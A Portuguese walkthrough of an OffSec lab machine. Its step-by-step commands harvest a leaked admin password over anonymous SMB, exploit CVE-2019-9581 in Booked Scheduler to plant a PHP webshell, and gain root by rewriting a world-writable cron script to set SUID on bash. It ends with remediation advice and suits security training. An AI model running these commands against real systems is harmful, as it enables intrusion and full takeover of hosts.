---
tags: [pentest, ctf, writeup, "offsec", "booked-scheduler"]
alvo: "192.168.197.64"
hostname: "zino"
plataforma: "OffSec / Proving Ground"
servico: "Booked Scheduler 2.7.5, SMB"
cve: "CVE-2019-9581"
nivel: "Easy"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — ZINO (192.168.197.64)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `50594.py` (exploit Booked Scheduler, copiado do ExploitDB).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → SMB share público "zino" (Logs) + HTTP :8003 Booked Scheduler
  → Enum SMB → misc.log vaza credencial admin:adminadmin
    → Booked Scheduler 2.7.5 (CVE-2019-9581) → upload webshell PHP → RCE como www-data
      → /etc/crontab → cleanup.py (rwxrwxrwx) executado por root a cada 3 min
        → substituir cleanup.py por chmod u+s /bin/bash → bash -p → root
```

**Resumo executivo:** A máquina expõe um share SMB anônimo com logs de sistema que vazam a senha do painel admin (`adminadmin`). Com essa credencial, o Booked Scheduler 2.7.5 permite upload de webshell PHP (CVE-2019-9581), dando RCE como `www-data`. Um script Python executado pelo cron de root tem permissões `rwxrwxrwx`, permitindo injeção de código que seta SUID no bash.

---

## Como pensar neste alvo

- **Observação inicial:** O nmap revelou SMB (139/445), HTTP na porta 8003 com diretório `/booked/`, e MySQL. O share SMB chamado `zino` com comentário "Logs" é imediatamente suspeito.
- **Restrição:** O MySQL (3306) rejeita conexões externas sem credencial. O FTP (21) não foi explorado pois SMB já deu o acesso.
- **Pergunta ofensiva:** "O share SMB está acessível anonimamente? Que logs estão expostos?"
- **Hipótese:** Logs de sistema frequentemente registram eventos de autenticação com credenciais em texto claro (ex: `passwd changed`, `Set application password`).
- **Teste → resultado:** `smbclient //192.168.197.64/zino -N -c "ls"` retornou o conteúdo do share sem senha. O arquivo `misc.log` continha a linha `Set application password "adminadmin"` — credencial válida para o Booked Scheduler.

---

## Conceitos para iniciante total

### SMB Share anônimo (null session)

- **O que é:** SMB (Server Message Block) é o protocolo de compartilhamento de arquivos do Windows/Linux (Samba). Um share configurado sem autenticação pode ser listado e lido por qualquer usuário na rede.
- **Por que o bug existe:** O administrador configurou o share `zino` com acesso de convidado (`guest ok = yes` no smb.conf), expondo o diretório de logs do usuário sem perceber que continham credenciais.
- **Efeito prático:** O atacante baixa arquivos de log que revelam a senha do painel web.
- **Analogia:** É como deixar uma pasta "Logs" numa pasta pública do Google Drive sem senha — qualquer pessoa com o link pode ler.

### CVE-2019-9581 — Booked Scheduler Authenticated File Upload RCE

- **O que é:** O Booked Scheduler 2.7.5 permite que um usuário administrador faça upload de um arquivo de favicon/logo no painel de gerenciamento de tema (`manage_theme.php`). A aplicação não valida o tipo real do arquivo, aceitando `.php` disfarçado.
- **Por que o bug existe:** A validação de upload verifica apenas o nome do campo no formulário, não o conteúdo MIME real do arquivo. Um arquivo PHP enviado como "favicon" é salvo em `Web/custom-favicon.php` e executado pelo servidor Apache normalmente.
- **Efeito prático:** Após login como admin, qualquer arquivo PHP é gravado em local acessível — dando RCE como o usuário do servidor web (`www-data`).

### Cron job com script gravável por todos (world-writable)

- **O que é:** O cron é o agendador de tarefas do Linux. Se um script executado pelo cron de root tiver permissão de escrita para todos (`rwxrwxrwx`), qualquer usuário pode substituir seu conteúdo.
- **Por que o bug existe:** O arquivo `/var/www/html/booked/cleanup.py` foi criado pelo serviço web com `www-data` como dono mas permissões `777`, provavelmente por descuido de configuração.
- **Efeito prático:** O atacante (como `www-data`) reescreve o script para executar `chmod u+s /bin/bash`. Na próxima execução do cron (máx. 3 min), root seta o SUID no bash, permitindo `bash -p` para shell root.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.197.64` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.167` |
| Hostname | `zino` (sem necessidade de adicionar ao /etc/hosts) |
| Ferramentas usadas | `nmap, smbclient, whatweb, searchsploit, curl, python3` |
| Wordlists | Nenhuma necessária nesta máquina |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** Descobrir todos os serviços expostos — máquinas OffSec frequentemente têm serviços em portas não-padrão.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.197.64
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-09 20:43 -0300
Nmap scan report for 192.168.197.64
Host is up (0.16s latency).
Not shown: 65529 filtered tcp ports (no-response)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3306/tcp open  mysql
8003/tcp open  mcreport

Nmap done: 1 IP address (1 host up) scanned in 26.50 seconds
```

**O que observar:** 139/445 (SMB) e 8003 (HTTP em porta não-padrão) são os vetores mais promissores. SMB anônimo é padrão comum em máquinas Easy.

**Decisão tomada:** Prosseguir para etapa 2 com as 6 portas encontradas.

### Etapa 2 — Versões e scripts nas portas encontradas

```bash
nmap -p21,22,139,445,3306,8003 -sC -sV -oN /tmp/nmap_192.168.197.64.txt 192.168.197.64
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p21,22,139,445,3306,8003` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers, smb-os-discovery) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 3.0.3
22/tcp   open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
3306/tcp open  mysql       MariaDB 10.3.24 or later (unauthorized)
8003/tcp open  http        Apache httpd 2.4.38
| http-ls: Volume /
| SIZE  TIME              FILENAME
| -     2019-02-05 21:02  booked/
|_
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Index of /

Host script results:
| smb-os-discovery:
|   OS: Windows 6.1 (Samba 4.9.5-Debian)
|   Computer name: zino
|   NetBIOS computer name: ZINO\x00
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|_  message_signing: disabled (dangerous, but default)
```

**O que observar:**
- `http-ls` no 8003 → diretório `/booked/` listado diretamente → aplicação Booked Scheduler
- `account_used: guest` → SMB aceita sessão anônima
- `smb-security-mode: message_signing: disabled` → sinal de configuração frouxa

**Decisão tomada:** Enumerar o share SMB anonimamente antes de qualquer coisa. Depois identificar a versão do Booked Scheduler.

---

## Fase 2 — Enumeração Web/Serviço

### SMB — Share anônimo

```bash
smbclient -L //192.168.197.64 -N
```

**Saída obtida:**

```
Sharename       Type      Comment
---------       ----      -------
zino            Disk      Logs
print$          Disk      Printer Drivers
IPC$            IPC       IPC Service (Samba 4.9.5-Debian)
```

O share `zino` com comentário "Logs" é o alvo. Listar o conteúdo:

```bash
smbclient //192.168.197.64/zino -N -c "ls"
```

**Saída obtida:**

```
  .bash_history     H        0  Tue Apr 28 12:35:28 2020
  error.log         N      265  Tue Apr 28 11:07:32 2020
  .bash_logout      H      220  Tue Apr 28 10:38:53 2020
  local.txt         N       33  Wed Sep  9 20:42:08 2026
  .bashrc           H     3526  Tue Apr 28 10:38:53 2020
  misc.log          N      424  Tue Apr 28 11:08:15 2020
  auth.log          N      368  Tue Apr 28 11:07:54 2020
  access.log        N     5464  Tue Apr 28 11:07:09 2020
  ftp               D        0  Tue Apr 28 11:12:56 2020
```

`local.txt` já está aqui — flag de usuário exposta via SMB. Baixar todos os arquivos relevantes:

```bash
smbclient //192.168.197.64/zino -N -c "get local.txt /tmp/local.txt; get auth.log /tmp/auth.log; get misc.log /tmp/misc.log"
```

Ler os logs em busca de credenciais:

```bash
cat /tmp/auth.log
```

```
Apr 28 08:16:54 zino useradd[1048]: new user: name=peter, UID=1001, GID=1001
Apr 28 08:17:01 zino passwd[1056]: pam_unix(passwd:chauthtok): password changed for peter
```

```bash
cat /tmp/misc.log
```

```
Apr 28 08:39:01 zino systemd[1]: Set application username "admin"
Apr 28 08:39:01 zino systemd[1]: Set application password "adminadmin"
```

**Credencial encontrada:** `admin:adminadmin` — aplicação Booked Scheduler na porta 8003.

### HTTP — Identificação da versão do Booked Scheduler

```bash
curl -sI http://192.168.197.64:8003/booked/ | grep -iE "server|x-powered|location"
whatweb http://192.168.197.64:8003/booked/
```

A versão foi confirmada via HTML da página de login:

```bash
curl -s http://192.168.197.64:8003/booked/Web/index.php | grep -i "v2\."
```

**Saída obtida:**

```html
<script src="scripts/js/jquery-ui-timepicker-addon.js?v=2.7.5"></script>
<a href="http://www.bookedscheduler.com">Booked Scheduler v2.7.5</a>
```

**Decisão tomada:** Versão 2.7.5 identificada → ir direto para searchsploit, não feroxbuster.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

```bash
searchsploit "booked scheduler"
```

**Saída obtida:**

```
Booked Scheduler 2.7.5 - Remote Command Execution (RCE) (Authenticated) | php/webapps/50594.py
Booked Scheduler 2.7.5 - Remote Command Execution (RCE)                 | php/webapps/46486.rb
Booked Scheduler 2.7.7 - Authenticated Directory Traversal              | php/webapps/48428.txt
```

O exploit `50594.py` (CVE-2019-9581) é exato para a versão encontrada — RCE autenticado via upload de webshell PHP.

```bash
searchsploit -m 50594 /tmp/
```

### Confirmar que o vetor existe no alvo

O exploit faz upload via `manage_theme.php`. Confirmar que o endpoint existe:

```bash
curl -so /dev/null -w "%{http_code}" http://192.168.197.64:8003/booked/Web/admin/manage_theme.php
```

**Saída:** `302` (redireciona para login — endpoint existe, só requer autenticação). Vetor confirmado.

Verificar campos reais do formulário de login:

```bash
curl -s http://192.168.197.64:8003/booked/Web/index.php | grep -i "input.*name"
```

**Saída:**

```html
id="email" name='email'
name='password'
name='captcha'
name='resume'
```

Campos batem com o exploit (`email` + `password`).

### Execução do exploit

O exploit faz três passos: (1) login para obter o CSRF token, (2) upload de `simple_shell.php` como "favicon" via `manage_theme.php`, (3) acessa `custom-favicon.php?cmd=` para execução.

```bash
python3 /usr/share/exploitdb/exploits/php/webapps/50594.py \
  http://192.168.197.64:8003 admin adminadmin
```

**Saída obtida:**

```
[+] Logged in successfully.
[+] Uploaded shell successfully
[+] http://192.168.197.64:8003/booked/Web/custom-favicon.php?cmd=
```

Shell PHP disponível em `custom-favicon.php`. Confirmar RCE:

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

RCE confirmado como `www-data`. A webshell usa `$_REQUEST["cmd"]`, então tanto GET quanto POST funcionam — POST via `--data-urlencode` evita problemas com caracteres especiais na URL.

---

## Fase 4 — Pós-exploração

Com RCE via webshell (shell não-interativo), todos os comandos são executados via `curl --data-urlencode "cmd=<comando>"`.

**Flag de usuário** (já obtida via SMB, confirmada aqui):

```bash
cat /tmp/local.txt
```

```
f9171ed5b70e32ca4cd5a44bcbd7dcf9
```

**Reconhecimento do ambiente:**

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=id && hostname && cat /etc/passwd | grep -v nologin | grep -v false"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
zino
root:x:0:0:root:/root:/bin/bash
peter:x:1001:1001::/home/peter:/bin/bash
```

---

## Fase 5 — Escalação de Privilégios

**Checklist executado:**

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=find / -perm -4000 -type f 2>/dev/null"
```

Nenhum SUID abusável (sem gdb, find, python com SUID).

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=cat /etc/crontab"
```

**Saída obtida:**

```
*/3 *   * * *   root    python /var/www/html/booked/cleanup.py
```

Cron job de root executando script Python a cada 3 minutos. Verificar permissões:

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=ls -la /var/www/html/booked/cleanup.py"
```

**Saída obtida:**

```
-rwxrwxrwx 1 www-data www-data 164 Apr 28  2020 /var/www/html/booked/cleanup.py
```

`rwxrwxrwx` — gravável por todos. `www-data` pode reescrever o script.

**Injetar payload no script:**

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=printf '#!/usr/bin/env python\nimport os\nos.system(\"chmod u+s /bin/bash\")\n' > /var/www/html/booked/cleanup.py"
```

Aguardar até 3 minutos pela execução do cron. Monitorar via loop:

```bash
until curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=ls -la /bin/bash" | grep -q "rws"; do sleep 5; done
```

Quando o SUID for setado, executar bash privilegiado:

```bash
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=/bin/bash -p -c 'id; cat /root/proof.txt'"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data)
662a9ca0b3731c4a4c8f176ca1684bcc
```

Root obtido via `euid=0` pelo SUID do bash.

**Flag de root:**

```
662a9ca0b3731c4a4c8f176ca1684bcc
```

---

## Alternativa visual com Burp Suite

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Acessar `http://192.168.197.64:8003/booked/Web/admin/manage_theme.php`
3. Proxy → Intercept → capturar o POST de upload de logo/favicon
4. Modificar o campo `FAVICON_FILE` para `simple_shell.php` com conteúdo PHP
5. Indicador de sucesso: resposta 200 e arquivo acessível em `custom-favicon.php`

**🤖 Como eu fiz (equivalente headless):**

```bash
# Login e upload feitos pelo exploit 50594.py
python3 /usr/share/exploitdb/exploits/php/webapps/50594.py \
  http://192.168.197.64:8003 admin adminadmin

# Execução de comandos via POST
curl -s "http://192.168.197.64:8003/booked/Web/custom-favicon.php" \
  --data-urlencode "cmd=id"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Reverse shell via `bash -i >& /dev/tcp/...` não conectou | Shell não-interativo da webshell não expande redirecionamento complexo normalmente | Abandonar reverse shell; operar diretamente via `curl --data-urlencode "cmd=..."` (P8: exfiltrar via web root) |
| Loop de monitoramento de SUID atingiu timeout de 2 min | Cron ainda não havia executado | Usar `run_in_background: true` com `until`-loop para monitorar sem bloquear |
| Exploit 50594.py travou aguardando `input()` no terminal | Script usa `input("$ ")` para shell interativa — não funciona sem TTY | Executar em background e usar curl diretamente no endpoint da webshell |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| SMB share anônimo com logs de credenciais | Share `zino` configurado com `guest ok = yes` expondo diretório do usuário que continha logs de configuração | Remover acesso anônimo ao share; mover logs para diretório fora do share; nunca logar senhas em texto claro |
| CVE-2019-9581 (File Upload RCE) | Booked Scheduler 2.7.5 não valida o tipo MIME real do arquivo de upload de tema | Atualizar para versão ≥2.8; validar tipo MIME server-side; não salvar uploads em diretório servido pelo Apache |
| Script cron com permissão `rwxrwxrwx` | `cleanup.py` criado com permissões abertas, permitindo modificação por qualquer usuário | `chmod 700 /var/www/html/booked/cleanup.py; chown root:root cleanup.py` |

---

## Glossário

- **SMB (Server Message Block)** — protocolo de compartilhamento de arquivos em rede; implementado no Linux pelo Samba.
- **Null session / sessão anônima** — acesso a um share SMB sem fornecer usuário ou senha.
- **CVE-2019-9581** — vulnerabilidade de upload irrestrito de arquivo no Booked Scheduler 2.7.5 que permite RCE autenticado.
- **RCE** — Remote Code Execution; execução de código arbitrário no servidor alvo.
- **Webshell** — arquivo PHP/ASP/etc. colocado no servidor que aceita comandos via parâmetro HTTP e os executa como o usuário do servidor web.
- **CSRF token** — token aleatório inserido em formulários para evitar requisições forjadas; o exploit captura o token do HTML antes de submeter o upload.
- **Cron job** — tarefa agendada no Linux, definida em `/etc/crontab` ou `/etc/cron.d/`; executada automaticamente no horário configurado.
- **rwxrwxrwx (777)** — permissão que concede leitura, escrita e execução para o dono, o grupo e todos os outros usuários do sistema.
- **SUID (Set User ID)** — bit de permissão que faz um binário executar com os privilégios do seu dono (geralmente root) em vez do usuário que o invocou.
- **`bash -p`** — flag que preserva o `euid` efetivo (root, quando SUID setado), em vez de rebaixar para o UID real do processo.
- **euid=0** — effective user ID = 0 (root); o processo tem privilégios de root mesmo rodando como `www-data`.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalar privilégios (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] SMB enumerado com null session antes de qualquer ferox
- [x] Logs baixados e lidos na íntegra (não apenas o nome do arquivo)
- [x] Credencial encontrada → testada imediatamente no serviço associado
- [x] Versão do Booked Scheduler confirmada via HTML antes de searchsploit
- [x] Vetor de upload confirmado (endpoint `manage_theme.php` responde)
- [x] Campos reais do formulário inspecionados no HTML
- [x] `find / -perm -4000` + `/etc/crontab` checados pós-foothold
- [x] Script cron verificado com `ls -la` antes de modificar
- [x] Flags localizadas por path real, conteúdo lido

---

## Cadeia de exploração resumida

```
nmap -p- → 6 portas: FTP, SSH, SMB, MySQL, HTTP:8003
  → nmap -sC -sV → SMB aceita guest; HTTP:8003 tem /booked/ (Booked Scheduler)
    → smbclient //IP/zino -N → misc.log vaza admin:adminadmin
      → Booked Scheduler v2.7.5 + CVE-2019-9581 (50594.py)
        → upload webshell PHP via manage_theme.php → RCE como www-data
          → /etc/crontab → cleanup.py (rwxrwxrwx) executado por root a cada 3 min
            → reescrever cleanup.py: chmod u+s /bin/bash
              → aguardar cron → /bin/bash -p -c 'cat /root/proof.txt' → root
```
